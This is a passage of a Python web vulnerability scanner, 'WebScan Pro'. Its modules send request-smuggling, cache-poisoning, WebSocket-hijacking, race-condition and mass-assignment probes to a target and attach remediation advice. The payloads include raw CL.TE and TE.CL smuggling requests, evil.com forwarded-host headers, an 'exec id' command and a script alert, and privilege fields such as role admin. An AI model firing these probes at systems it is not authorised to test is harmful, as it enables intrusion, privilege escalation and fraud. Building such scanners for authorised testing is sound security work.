                            "1. Use realpath() / GetFullPathName() to resolve paths\n"
                            "2. Whitelist allowed directories\n"
                            "3. Block backslash characters in file path params\n"
                            "4. Run web server with minimal file system permissions"),
                    })
                    vuln(f"Windows Path Traversal [{pname}] — {desc}", "Critical")
                    found = True
                    break
            except Exception:
                pass
    if not found:
        good("Windows Path Traversal: No Windows traversal found")
    _module_done("win_traversal")


# ═══ SCAN HISTORY DATABASE (v14.0) ════════════════════════════════
def _init_history_db():
    """Initialize SQLite scan history database."""
    db_path = os.path.expanduser("~/.webscan_history.db")
    try:
        import sqlite3 as _sq
        conn = _sq.connect(db_path)
        c = conn.cursor()
        c.execute("""CREATE TABLE IF NOT EXISTS scans (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TEXT,
            target TEXT,
            version TEXT,
            critical INTEGER,
            high INTEGER,
            medium INTEGER,
            low INTEGER,
            info INTEGER,
            total INTEGER,
            risk_score REAL,
            modules_run TEXT,
            report_path TEXT
        )""")
        c.execute("""CREATE TABLE IF NOT EXISTS findings (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            scan_id INTEGER,
            category TEXT,
            severity TEXT,
            type TEXT,
            url TEXT,
            detail TEXT,
            FOREIGN KEY(scan_id) REFERENCES scans(id)
        )""")
        conn.commit()
        conn.close()
        return db_path
    except Exception as _e:
        warn(f"History DB init failed: {_e}")
        return None


def save_scan_history(target, report_path=""):
    """Save scan results to history database."""
    section("SCAN HISTORY — SAVING TO DATABASE","💾")
    db_path = _init_history_db()
    if not db_path:
        return
    try:
        import sqlite3 as _sq
        counts = _sev_counts()
        total  = _total()
        score  = _risk_score()
        ts     = datetime.datetime.now().isoformat()
        modules_run = json.dumps(list(FINDINGS.keys()))
        conn = _sq.connect(db_path)
        c = conn.cursor()
        # Insert scan record
        c.execute("""INSERT INTO scans
            (timestamp,target,version,critical,high,medium,low,info,total,risk_score,modules_run,report_path)
            VALUES (?,?,?,?,?,?,?,?,?,?,?,?)""",
            (ts, target, VERSION,
             counts.get("Critical",0), counts.get("High",0),
             counts.get("Medium",0),   counts.get("Low",0),
             counts.get("Info",0),     total, score,
             modules_run, report_path))
        scan_id = c.lastrowid
        # Insert individual findings
        for cat, items in FINDINGS.items():
            for item in (items if isinstance(items, list) else []):
                if isinstance(item, dict):
                    c.execute("""INSERT INTO findings
                        (scan_id,category,severity,type,url,detail) VALUES (?,?,?,?,?,?)""",
                        (scan_id, cat,
                         item.get("severity","Info"),
                         item.get("type",cat),
                         item.get("url",target),
                         str(item.get("detail",""))[:500]))
        conn.commit()
        # Compare with last scan
        c.execute("""SELECT id,timestamp,critical,high,medium,total,risk_score
                     FROM scans WHERE target=? ORDER BY id DESC LIMIT 2""", (target,))
        rows = c.fetchall()
        conn.close()
        good(f"Scan history saved (ID: {scan_id}) — {db_path}")
        if len(rows) >= 2:
            curr = rows[0]; prev = rows[1]
            info(f"\n  ── COMPARISON WITH LAST SCAN ({prev[1][:16]}) ──")
            diff_crit = curr[2] - prev[2]
            diff_high = curr[3] - prev[3]
            diff_total = curr[5] - prev[5]
            diff_score = curr[6] - prev[6]
            icon_c = "🔴 +" if diff_crit > 0 else ("🟢 " if diff_crit < 0 else "  ")
            icon_h = "🔴 +" if diff_high > 0 else ("🟢 " if diff_high < 0 else "  ")
            icon_t = "🔴 +" if diff_total > 0 else ("🟢 " if diff_total < 0 else "  ")
            info(f"  Critical : {prev[2]} → {curr[2]}  ({icon_c}{diff_crit})")
            info(f"  High     : {prev[3]} → {curr[3]}  ({icon_h}{diff_high})")
            info(f"  Total    : {prev[5]} → {curr[5]}  ({icon_t}{diff_total})")
            info(f"  Risk     : {prev[6]:.1f} → {curr[6]:.1f}  ({'+' if diff_score>0 else ''}{diff_score:.1f})")
    except Exception as _e:
        warn(f"History DB save failed: {_e}")


def show_scan_history(target=None, limit=10):
    """Show past scan history."""
    db_path = os.path.expanduser("~/.webscan_history.db")
    if not os.path.isfile(db_path):
        info("No scan history found"); return
    try:
        import sqlite3 as _sq
        conn = _sq.connect(db_path)
        c = conn.cursor()
        if target:
            c.execute("""SELECT id,timestamp,target,critical,high,medium,total,risk_score
                         FROM scans WHERE target=? ORDER BY id DESC LIMIT ?""", (target, limit))
        else:
            c.execute("""SELECT id,timestamp,target,critical,high,medium,total,risk_score
                         FROM scans ORDER BY id DESC LIMIT ?""", (limit,))
        rows = c.fetchall()
        conn.close()
        section("SCAN HISTORY","📚")
        print(f"  {'ID':>4}  {'Date':16}  {'Target':30}  {'Crit':>4}  {'High':>4}  {'Med':>4}  {'Total':>5}  Score")
        print("  " + "─"*80)
        for row in rows:
            print(f"  {row[0]:>4}  {str(row[1])[:16]:16}  {str(row[2])[:30]:30}  "
                  f"{row[3]:>4}  {row[4]:>4}  {row[5]:>4}  {row[6]:>5}  {row[7]:.1f}")
    except Exception as _e:
        warn(f"History DB read failed: {_e}")


# ═══ COMPLIANCE REPORT (v14.0) ═════════════════════════════════════
def _build_compliance_report(target, out_path):
    """Build OWASP Top 10 + PCI-DSS compliance report."""
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    # Map findings to OWASP Top 10 2021
    owasp_map = {
        "A01:2021 — Broken Access Control":    ["idor","authn_bypass","lfi","path_norm","privesc","rfi","win_traversal"],
        "A02:2021 — Cryptographic Failures":   ["ssl","cookies","jwt"],
        "A03:2021 — Injection":                ["sqli","blind_sqli","xss","stored_xss","cmdi","ssti","ldap_inject","xpath_inject","json_inject","nosql_inject","null_byte"],
        "A04:2021 — Insecure Design":          ["biz_logic_adv","csrf","race_condition","business_logic"],
        "A05:2021 — Security Misconfiguration":["headers","methods","csp_analysis","cors","graphql","soap_wsdl","exposed_services"],
        "A06:2021 — Vulnerable Components":    ["cve_scan","cve_exploit","nuclei"],
        "A07:2021 — Auth & Identity Failures": ["authn_bypass","jwt","session_fix","mfa_bypass","rate_bypass","login_brute"],
        "A08:2021 — Software & Data Integrity":["deserial","dep_confusion"],
        "A09:2021 — Logging & Monitoring":     ["info_disclosure","error_exposed"],
        "A10:2021 — SSRF":                     ["ssrf","oob_blind"],
    }
    # PCI-DSS requirements mapping
    pci_map = {
        "PCI Req 6.3 — Injection protection":          ["sqli","blind_sqli","cmdi","ldap_inject"],
        "PCI Req 6.4 — XSS protection":                ["xss","stored_xss","dom_xss"],
        "PCI Req 6.5 — Broken Auth":                   ["authn_bypass","session_fix","jwt","mfa_bypass"],
        "PCI Req 6.6 — Sensitive data exposure":       ["ssl","cookies","env_exposure","sensitive"],
        "PCI Req 6.7 — CSRF protection":               ["csrf"],
        "PCI Req 6.8 — Access control":                ["idor","privesc","cors"],
        "PCI Req 6.9 — SSRF protection":               ["ssrf","rfi"],
        "PCI Req 11.3 — Security testing":             ["nuclei","openvas_scan","nessus_scan"],
    }
    all_cats = set(FINDINGS.keys())

    def _check(cats_needed):
        """Return (status, found_issues) for a compliance check."""
        issues = [c for c in cats_needed if c in all_cats and FINDINGS.get(c)]
        if issues:
            return "FAIL", issues
        return "PASS", []

    # Build OWASP rows
    owasp_rows = ""
    owasp_pass = owasp_fail = 0
    for req, cats in owasp_map.items():
        status, issues = _check(cats)
        color = "#c0392b" if status == "FAIL" else "#27ae60"
        icon  = "✗" if status == "FAIL" else "✓"
        if status == "FAIL": owasp_fail += 1
        else: owasp_pass += 1
        issue_list = ", ".join(CAT_TITLES.get(c,("","",c))[1] for c in issues[:3]) if issues else "—"
        owasp_rows += f"""<tr>
<td>{req}</td>
<td style="color:{color};font-weight:bold;text-align:center">{icon} {status}</td>
<td style="font-size:.85em;color:#7f8c8d">{issue_list}</td>
</tr>"""

    # Build PCI rows
    pci_rows = ""
    pci_pass = pci_fail = 0
    for req, cats in pci_map.items():
        status, issues = _check(cats)
        color = "#c0392b" if status == "FAIL" else "#27ae60"
        icon  = "✗" if status == "FAIL" else "✓"
        if status == "FAIL": pci_fail += 1
        else: pci_pass += 1
        issue_list = ", ".join(CAT_TITLES.get(c,("","",c))[1] for c in issues[:3]) if issues else "—"
        pci_rows += f"""<tr>
<td>{req}</td>
<td style="color:{color};font-weight:bold;text-align:center">{icon} {status}</td>
<td style="font-size:.85em;color:#7f8c8d">{issue_list}</td>
</tr>"""

    html = f"""<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><title>Compliance Report</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'Segoe UI',sans-serif;background:#f4f6f9;color:#2c3e50}}
.header{{background:linear-gradient(135deg,#1a1a2e,#0f3460);color:#fff;padding:40px;text-align:center}}
.header h1{{font-size:2em;font-weight:300;letter-spacing:2px}}
.header p{{opacity:.7;margin-top:8px}}
.container{{max-width:900px;margin:30px auto;padding:0 20px}}
.card{{background:#fff;border-radius:10px;padding:24px;margin-bottom:20px;box-shadow:0 2px 10px rgba(0,0,0,.08)}}
.card h2{{font-size:1.2em;border-bottom:2px solid #eee;padding-bottom:12px;margin-bottom:16px}}
.score-row{{display:flex;gap:20px;margin-bottom:20px}}
.score-box{{flex:1;text-align:center;padding:20px;border-radius:8px;color:#fff}}
.score-box.pass{{background:#27ae60}} .score-box.fail{{background:#c0392b}}
.score-box .num{{font-size:2.5em;font-weight:bold}}
.score-box .lbl{{font-size:.85em;opacity:.9}}
table{{width:100%;border-collapse:collapse}}
th{{background:#1a1a2e;color:#fff;padding:10px 14px;text-align:left;font-size:.9em}}
td{{padding:10px 14px;border-bottom:1px solid #eee;font-size:.9em}}
tr:hover td{{background:#f8f9fa}}
.footer{{text-align:center;padding:20px;color:#95a5a6;font-size:.8em}}
</style></head><body>
<div class="header">
<h1>🔒 COMPLIANCE REPORT</h1>
<p>Target: {target} &nbsp;|&nbsp; {ts_str} &nbsp;|&nbsp; WebScan Pro v{VERSION}</p>
</div>
<div class="container">

<div class="card">
<h2>📋 OWASP Top 10 — 2021 Compliance</h2>
<div class="score-row">
  <div class="score-box pass"><div class="num">{owasp_pass}</div><div class="lbl">PASS</div></div>
  <div class="score-box fail"><div class="num">{owasp_fail}</div><div class="lbl">FAIL</div></div>
</div>
<table><tr><th>OWASP Category</th><th style="width:100px">Status</th><th>Issues Found</th></tr>
{owasp_rows}</table></div>

<div class="card">
<h2>💳 PCI-DSS Compliance (Relevant Requirements)</h2>
<div class="score-row">
  <div class="score-box pass"><div class="num">{pci_pass}</div><div class="lbl">PASS</div></div>
  <div class="score-box fail"><div class="num">{pci_fail}</div><div class="lbl">FAIL</div></div>
</div>
<table><tr><th>PCI-DSS Requirement</th><th style="width:100px">Status</th><th>Issues Found</th></tr>
{pci_rows}</table></div>

</div>
<div class="footer">WebScan Pro v{VERSION} — Compliance Report — Confidential</div>
</body></html>"""

    with open(out_path,"w",encoding="utf-8") as f:
        f.write(html)
    good(f"Compliance Report saved: {out_path}")


# ═══ WEBHOOK NOTIFICATION (v14.0) ══════════════════════════════════
def send_webhook_notification(url, webhook_url):
    """Send scan completion webhook notification."""
    if not webhook_url:
        return
    section("WEBHOOK — SCAN COMPLETE NOTIFICATION","🔔")
    counts = _sev_counts()
    payload = {
        "event": "scan_complete",
        "tool": f"WebScan Pro v{VERSION}",
        "target": url,
        "timestamp": datetime.datetime.now().isoformat(),
        "findings": {
            "critical": counts.get("Critical",0),
            "high":     counts.get("High",0),
            "medium":   counts.get("Medium",0),
            "low":      counts.get("Low",0),
            "total":    _total(),
        },
        "risk_score": _risk_score(),
    }
    try:
        data = json.dumps(payload).encode()
        req = _ur.Request(webhook_url, data=data,
                          headers={"Content-Type":"application/json"}, method="POST")
        _ur.urlopen(req, timeout=10)
        good(f"Webhook sent to {webhook_url[:50]}...")
    except Exception as _e:
        warn(f"Webhook failed: {_e}")



# ═══════════════════════════════════════════════════════════════════
# WebScan Pro v15.0 — MODULES 125–144 + PROFESSIONAL INTELLIGENCE
# ═══════════════════════════════════════════════════════════════════

# ═══ MODULE 125 — HTTP REQUEST SMUGGLING (v15.0) ══════════════════
def http_request_smuggling_scan(url):
    """MODULE 125 — HTTP Request Smuggling: CL.TE, TE.CL, TE.TE variants."""
    if _module_skip("http_smuggling"):
        info("Skipping HTTP Request Smuggling (already done)"); return
    section("MODULE 125 — HTTP REQUEST SMUGGLING","📦")
    parsed = _up(url)
    host   = parsed.netloc
    scheme = parsed.scheme
    port   = 443 if scheme == "https" else 80
    if ":" in host:
        host, port_str = host.rsplit(":",1)
        port = int(port_str)
    found = False

    def _raw_request(payload_bytes, use_tls=False, timeout=8):
        """Send raw HTTP request bytes and return response bytes."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            s.connect((host, port))
            if use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            s.sendall(payload_bytes)
            resp = b""
            while True:
                try:
                    chunk = s.recv(4096)
                    if not chunk: break
                    resp += chunk
                    if len(resp) > 8192: break
                except Exception: break
            s.close()
            return resp.decode("utf-8","ignore")
        except Exception:
            return ""

    use_tls = scheme == "https"
    path    = parsed.path or "/"

    # ── CL.TE Test ──
    # Content-Length says body is 6 bytes, Transfer-Encoding chunked says it's 0 (empty)
    # The smuggled "G" becomes the start of the next request
    cl_te_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Length: 6\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Connection: keep-alive\r\n\r\n"
        "0\r\n\r\n"
        "G"
    ).encode()

    # ── TE.CL Test ──
    te_cl_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Content-Length: 3\r\n"
        "Connection: keep-alive\r\n\r\n"
        "1\r\n"
        "G\r\n"
        "0\r\n\r\n"
    ).encode()

    # ── TE.TE obfuscation Test ──
    te_te_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Transfer-Encoding: identity\r\n"  # Obfuscated second TE header
        "Connection: keep-alive\r\n\r\n"
        "0\r\n\r\n"
        "X"
    ).encode()

    tests = [
        ("CL.TE", cl_te_payload),
        ("TE.CL", te_cl_payload),
        ("TE.TE", te_te_payload),
    ]

    for variant, payload in tests:
        try:
            # Baseline: a well-formed request, timed.
            normal_req = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()
            _t0 = time.time()
            _ = _raw_request(normal_req, use_tls, timeout=8)
            base_t = time.time() - _t0

            # Smuggling probe, timed with a larger cap. A genuine CL.TE/TE.CL
            # desync makes the back-end wait for a terminating chunk that never
            # arrives, so the probe hangs far longer than a normal request.
            _t1 = time.time()
            resp = _raw_request(payload, use_tls, timeout=12)
            smug_t = time.time() - _t1

            # Only a large, specific time delta is treated as evidence. A plain
            # "400 Bad Request"/"405"/closed connection is CORRECT rejection of a
            # malformed request, NOT smuggling, so those are no longer flagged.
            if smug_t >= 5.0 and (smug_t - base_t) > 4.0:
                sev = "High"
                add("http_smuggling", {
                    "type": f"HTTP Request Smuggling ({variant})",
                    "severity": sev,
                    "confirmed": False,
                    "url": url,
                    "variant": variant,
                    "detail": (
                        f"{variant} time-based desync indicator: the smuggling probe took "
                        f"{smug_t:.1f}s vs a {base_t:.1f}s baseline (+{smug_t-base_t:.1f}s), which is "
                        "consistent with the back-end waiting for a terminating chunk. "
                        "Verify manually before reporting — timing can also be caused by load."),
                    "remediation": (
                        "1. Normalize Transfer-Encoding headers on all proxies\n"
                        "2. Reject ambiguous requests at the front-end\n"
                        "3. Use HTTP/2 end-to-end (eliminates CL/TE ambiguity)\n"
                        "4. Disable HTTP keep-alive between front-end and back-end\n"
                        "5. Configure server to reject requests with both CL and TE"),
                    "evidence": f"baseline {base_t:.1f}s vs probe {smug_t:.1f}s (+{smug_t-base_t:.1f}s)",
                })
                vuln(f"HTTP Request Smuggling ({variant}) — time-based indicator (+{smug_t-base_t:.1f}s) at {url}", sev)
                found = True
        except Exception:
            pass

    if not found:
        good("HTTP Request Smuggling: No desync vulnerability detected")
    _module_done("http_smuggling")


# ═══ MODULE 126 — CACHE POISONING (v15.0) ═════════════════════════
def cache_poisoning_scan(url):
    """MODULE 126 — Web cache poisoning and cache deception detection."""
    if _module_skip("cache_poison"):
        info("Skipping Cache Poisoning (already done)"); return
    section("MODULE 126 — CACHE POISONING / DECEPTION","🗑")
    found = False

    # Cache poisoning test headers
    poison_headers = [
        {"X-Forwarded-Host": "evil.com"},
        {"X-Forwarded-Scheme": "nothttps"},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Host": "evil.com"},
        {"X-Forwarded-Server": "evil.com"},
        {"X-HTTP-Host-Override": "evil.com"},
        {"Forwarded": "host=evil.com"},
        {"X-Original-URL": "/admin"},
        {"X-Rewrite-URL": "/admin"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
    ]

    try:
        # Baseline request
        r0 = SESSION.get(url, timeout=TIMEOUT, verify=False)
        baseline = r0.text
        cache_headers = {k.lower():v for k,v in r0.headers.items()}
        is_cached = any(h in cache_headers for h in
                        ["cache-control","x-cache","cf-cache-status","age","x-varnish","via"])

        for phdr in poison_headers:
            try:
                r = SESSION.get(url, headers=phdr, timeout=TIMEOUT, verify=False)
                # Check if the poison header value appeared in response (reflected)
                for hval in phdr.values():
                    if hval in r.text and hval not in baseline:
                        add("cache_poison", {
                            "type": "Cache Poisoning via Unkeyed Header",
                            "severity": "High",
                            "url": url,
                            "header": list(phdr.keys())[0],
                            "value": hval,
                            "detail": (
                                f"Header '{list(phdr.keys())[0]}: {hval}' reflected in response. "
                                "If this URL is cached, all users receive the poisoned response. "
                                "Can be used for XSS, open redirect, or defacement at scale."),
                            "remediation": (
                                "1. Add unkeyed headers to cache key\n"
                                "2. Never trust or reflect X-Forwarded-* headers without validation\n"
                                "3. Use Vary header to key cache on relevant headers\n"
                                "4. Configure CDN to strip attacker-controlled headers"),
                        })
                        vuln(f"Cache Poisoning via {list(phdr.keys())[0]}", "High")
                        found = True
                        break
            except Exception:
                pass

        # Web Cache Deception test
        # Access /account/nonexistent.css — static file extension tricks CDN into caching auth page
        deception_paths = [
            "/account/test.css","/profile/test.jpg","/dashboard/hack.js",
            "/settings/evil.png","/api/user/style.css",
        ]
        for dpath in deception_paths:
            try:
                r1 = SESSION.get(_up(url).scheme+"://"+_up(url).netloc+dpath,
                                  timeout=TIMEOUT, verify=False)
                if r1.status_code == 200:
                    resp_l = r1.text.lower()
                    if any(s in resp_l for s in ["account","profile","email",
                                                   "password","user","dashboard"]):
                        rh = {k.lower():v for k,v in r1.headers.items()}
                        if any(h in rh for h in ["cache-control","x-cache","age"]):
                            add("cache_poison", {
                                "type": "Web Cache Deception",
                                "severity": "High",
                                "url": _up(url).scheme+"://"+_up(url).netloc+dpath,
                                "detail": f"Authenticated page content accessible via static-looking path '{dpath}' and may be cached — attackers can steal other users' session data",
                                "remediation": (
                                    "1. Cache only on Content-Type, not URL extension\n"
                                    "2. Set Cache-Control: no-store on authenticated pages\n"
                                    "3. Validate that cached paths match application routes"),
                            })
                            vuln(f"Web Cache Deception: {dpath}", "High")
                            found = True
                            break
            except Exception:
                pass

    except Exception as _e:
        warn(f"Cache Poisoning error: {_e}")

    if not found:
        good("Cache Poisoning: No cache poisoning vulnerability found")
    _module_done("cache_poison")


# ═══ MODULE 127 — WEBSOCKET SECURITY (v15.0) ══════════════════════
def websocket_security_scan(url):
    """MODULE 127 — WebSocket security: CSWSH, injection, hijacking."""
    if _module_skip("websocket"):
        info("Skipping WebSocket Security (already done)"); return
    section("MODULE 127 — WEBSOCKET SECURITY","🔌")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    ws_base = base.replace("https://","wss://").replace("http://","ws://")
    found  = False

    # Common WS endpoints
    ws_paths = ["/ws","/websocket","/socket","/chat","/live",
                "/realtime","/events","/stream","/api/ws","/io"]

    # Check if WebSocket upgrade is possible
    ws_found_endpoints = []
    for path in ws_paths:
        try:
            r = SESSION.get(base+path, timeout=TIMEOUT, verify=False,
                           headers={"Upgrade":"websocket","Connection":"Upgrade",
                                    "Sec-WebSocket-Key":"dGhlIHNhbXBsZSBub25jZQ==",
                                    "Sec-WebSocket-Version":"13"})
            if r.status_code in (101, 200, 400, 426):
                ws_found_endpoints.append(base+path)
                info(f"  WebSocket: potential endpoint {base+path} (HTTP {r.status_code})")
        except Exception:
            pass

    # Also scan page source for ws:// / wss:// URLs
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        ws_urls = re.findall(r'["\']?(wss?://[^"\'>\s]+)["\']?', r.text)
        for wu in ws_urls:
            ws_found_endpoints.append(wu)
            info(f"  WebSocket URL found in source: {wu}")
    except Exception:
        pass

    ws_found_endpoints = list(set(ws_found_endpoints))

    if not ws_found_endpoints:
        good("WebSocket: No WebSocket endpoints detected")
        _module_done("websocket"); return

    # Test Cross-Site WebSocket Hijacking (CSWSH)
    for ep in ws_found_endpoints[:3]:
        try:
            # Test: Can we connect with a cross-origin Origin header?
            r = SESSION.get(ep.replace("ws://","http://").replace("wss://","https://"),
                           timeout=TIMEOUT, verify=False,
                           headers={"Origin": "https://evil.com",
                                    "Upgrade": "websocket",
                                    "Connection": "Upgrade",
                                    "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                                    "Sec-WebSocket-Version": "13"})
            if r.status_code == 101:
                add("websocket", {
                    "type": "Cross-Site WebSocket Hijacking (CSWSH)",
                    "severity": "High",
                    "url": ep,
                    "detail": (
                        f"WebSocket at {ep} accepts connections from arbitrary origins "
                        "(Origin: evil.com accepted). Attacker can read/send messages as victim."),
                    "remediation": (
                        "1. Validate Origin header on WebSocket handshake\n"
                        "2. Only accept connections from trusted origins\n"
                        "3. Use CSRF tokens in WebSocket connection URL\n"
                        "4. Implement proper WebSocket authentication"),
                })
                vuln(f"CSWSH at {ep}", "High")
                found = True

            # Check if no authentication on WS endpoint
            if r.status_code not in (401, 403):
                add("websocket", {
                    "type": "Unauthenticated WebSocket Endpoint",
                    "severity": "Medium",
                    "url": ep,
                    "detail": f"WebSocket endpoint {ep} accessible without authentication",
                    "remediation": "Require authentication before WebSocket upgrade. Validate session cookies on handshake.",
                })
                found = True

        except Exception:
            pass

    # WS injection payloads (send to any ws endpoint found in source)
    ws_injection_payloads = [
        '{"type":"subscribe","channel":"../admin"}',
        '{"user":"admin","cmd":"exec","args":"id"}',
        '<script>alert(1)</script>',
        '{"__proto__":{"admin":true}}',
        '{"type":"message","data":"\'OR\'1\'=\'1"}',
    ]
    if ws_found_endpoints:
        add("websocket", {
            "type": "WebSocket Endpoints Detected",
            "severity": "Info",
            "url": ws_found_endpoints[0],
            "endpoints": ws_found_endpoints[:5],
            "detail": f"WebSocket endpoints found: {ws_found_endpoints[:5]}. Manual injection testing recommended with ws-harness or Burp Suite.",
            "injection_payloads": ws_injection_payloads[:3],
            "remediation": "Validate all WebSocket message input. Apply same security controls as HTTP endpoints.",
        })

    if not found:
        good("WebSocket: Endpoints found but no critical vulnerabilities detected")
    _module_done("websocket")


# ═══ MODULE 128 — RACE CONDITION (v15.0) ══════════════════════════
def race_condition_scan(url):
    """MODULE 128 — Race condition detection via parallel requests."""
    if _module_skip("race_condition"):
        info("Skipping Race Condition (already done)"); return
    section("MODULE 128 — RACE CONDITION","🏁")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    # Endpoints likely to have race conditions
    race_targets = [
        (base+"/api/coupon/apply",    {"code":"SAVE10","user_id":"1"}),
        (base+"/api/gift/redeem",     {"code":"GIFT123"}),
        (base+"/api/vote",            {"item_id":"1"}),
        (base+"/api/like",            {"post_id":"1"}),
        (base+"/api/checkout",        {"cart_id":"1"}),
        (base+"/api/transfer",        {"amount":"100","to":"attacker"}),
        (base+"/api/signup/bonus",    {"user_id":"1"}),
        (base+"/api/referral/claim",  {"code":"REF123"}),
    ]

    def _parallel_post(ep, data, n=15):
        """Send N parallel requests simultaneously."""
        import threading
        results = []
        lock    = threading.Lock()

        def _do():
            try:
                r = SESSION.post(ep, json=data, timeout=TIMEOUT, verify=False)
                with lock:
                    results.append((r.status_code, r.text[:200]))
            except Exception:
                pass

        threads = [threading.Thread(target=_do) for _ in range(n)]
        # Start all threads simultaneously (as close as possible)
        for t in threads: t.daemon = True
        for t in threads: t.start()
        for t in threads: t.join(timeout=TIMEOUT+2)
        return results

    for ep, payload in race_targets:
        try:
            # First check if endpoint exists
            check = SESSION.post(ep, json=payload, timeout=TIMEOUT, verify=False)
            if check.status_code not in (200, 201, 400, 422, 429): continue

            info(f"  Race: testing {ep}...")
            results = _parallel_post(ep, payload, n=15)
            if not results: continue

            # Analyze results for race condition signs
            statuses   = [r[0] for r in results]
            success_ct = sum(1 for s in statuses if s in (200, 201))
            resp_texts  = [r[1].lower() for r in results]

            # Multiple successes = potential race condition (should only succeed once)
            success_signs = ["success","applied","redeemed","credited","ok","true","bonus","claimed"]
            success_responses = sum(1 for t in resp_texts
                                    if any(s in t for s in success_signs))

            if success_responses > 1:
                add("race_condition", {
                    "type": "Race Condition",
                    "severity": "High",
                    "url": ep,
                    "parallel_requests": 15,
                    "success_responses": success_responses,
                    "detail": (
                        f"Race condition at {ep}: {success_responses}/15 parallel requests succeeded "
                        f"where only 1 should. Attackers can apply coupons multiple times, "
                        "claim bonuses repeatedly, or double-spend funds."),
                    "remediation": (
                        "1. Use database-level atomic operations (SELECT FOR UPDATE)\n"
                        "2. Implement idempotency keys on all state-changing operations\n"
                        "3. Use Redis SETNX for distributed locks\n"
                        "4. Apply request rate limiting per user per endpoint\n"
                        "5. Validate state before and inside a database transaction"),
                })
                vuln(f"Race Condition at {ep} — {success_responses}/15 parallel requests succeeded", "High")
                found = True
        except Exception:
            pass

    if not found:
        good("Race Condition: No race conditions detected")
    _module_done("race_condition")


# ═══ MODULE 129 — MASS ASSIGNMENT (v15.0) ═════════════════════════
def mass_assignment_scan(url):
    """MODULE 129 — Mass assignment / over-posting vulnerability detection."""
    if _module_skip("mass_assign"):
        info("Skipping Mass Assignment (already done)"); return
    section("MODULE 129 — MASS ASSIGNMENT / OVER-POSTING","📋")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    api_endpoints = [
        (base+"/api/users/profile",   "PUT"),
        (base+"/api/user",            "PUT"),
        (base+"/api/account",         "PUT"),
        (base+"/api/users/update",    "POST"),
        (base+"/api/register",        "POST"),
        (base+"/api/signup",          "POST"),
        (base+"/api/profile",         "PATCH"),
    ]

    # Privileged fields that should NOT be mass-assignable
    privileged_payloads = [
        {"role": "admin"},
        {"is_admin": True},
        {"admin": True},
        {"is_verified": True},
        {"email_verified": True},
        {"balance": 99999},
        {"credits": 99999},
        {"plan": "enterprise"},
        {"subscription": "premium"},
        {"permissions": ["read","write","delete","admin"]},
        {"user_level": 9},
        {"account_type": "admin"},
        {"verified": True},
        {"banned": False},
        {"is_staff": True},
        {"is_superuser": True},
        {"two_factor_enabled": False},
    ]

    hdrs = {"Content-Type":"application/json","Accept":"application/json"}

    for ep, method in api_endpoints:
        try:
            for payload in privileged_payloads:
                try:
                    if method == "PUT":
                        r = SESSION.put(ep, json=payload, headers=hdrs,
                                        timeout=TIMEOUT, verify=False)
                    elif method == "PATCH":
                        r = SESSION.patch(ep, json=payload, headers=hdrs,
                                          timeout=TIMEOUT, verify=False)
                    else:
                        r = SESSION.post(ep, json=payload, headers=hdrs,
                                         timeout=TIMEOUT, verify=False)

                    if r.status_code in (200, 201):
                        resp_l = r.text.lower()
                        for field, value in payload.items():
                            if str(value).lower() in resp_l or field in resp_l:
                                add("mass_assign", {
                                    "type": "Mass Assignment / Over-posting",
                                    "severity": "High",
                                    "url": ep,
                                    "method": method,
                                    "payload": payload,
                                    "detail": (
                                        f"Server accepted privileged field '{field}={value}' via {method} {ep}. "
                                        "Attacker may escalate privileges or manipulate account properties."),
                                    "remediation": (
                                        "1. Use allowlist (not denylist) for accepted fields\n"
                                        "2. Use DTOs/serializers that explicitly define accepted fields\n"
                                        "3. Never bind request data directly to model objects\n"
                                        "4. Mark sensitive model fields as readonly"),
                                })
                                vuln(f"Mass Assignment [{field}={value}] at {ep}", "High")
                                found = True
                                break
                except Exception:
                    pass
        except Exception:
            pass

    if not found:
        good("Mass Assignment: No over-posting vulnerability found")
    _module_done("mass_assign")


# ═══ MODULE 130 — HTTP PARAMETER POLLUTION (v15.0) ════════════════
def http_parameter_pollution_scan(url):
    """MODULE 130 — HTTP Parameter Pollution (HPP) detection."""
    if _module_skip("hpp"):
        info("Skipping HTTP Parameter Pollution (already done)"); return
    section("MODULE 130 — HTTP PARAMETER POLLUTION","🔀")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False

    if not params:
        # Try common params
        params = {"id":["1"],"user":["admin"],"action":["view"],"page":["1"]}

    # Test HPP by duplicating params with different values
    for pname in list(params.keys())[:3]:
        orig_val = params[pname][0]
        # Send duplicate param — server behavior varies:
        # Some use first, some use last, some concatenate
        test_cases = [
            # (description, url_suffix)
            (f"Duplicate param — first=legit, second=injected",
             f"{base}{parsed.path}?{pname}={orig_val}&{pname}=injected_hpp_value"),
            (f"Duplicate param — first=injected, second=legit",
             f"{base}{parsed.path}?{pname}=injected_hpp_value&{pname}={orig_val}"),
            (f"Array param pollution",
             f"{base}{parsed.path}?{pname}[]={orig_val}&{pname}[]=injected"),
        ]

        try:
            # Baseline
            r0 = SESSION.get(f"{base}{parsed.path}?{pname}={orig_val}",
                             timeout=TIMEOUT, verify=False)
            baseline_text = r0.text

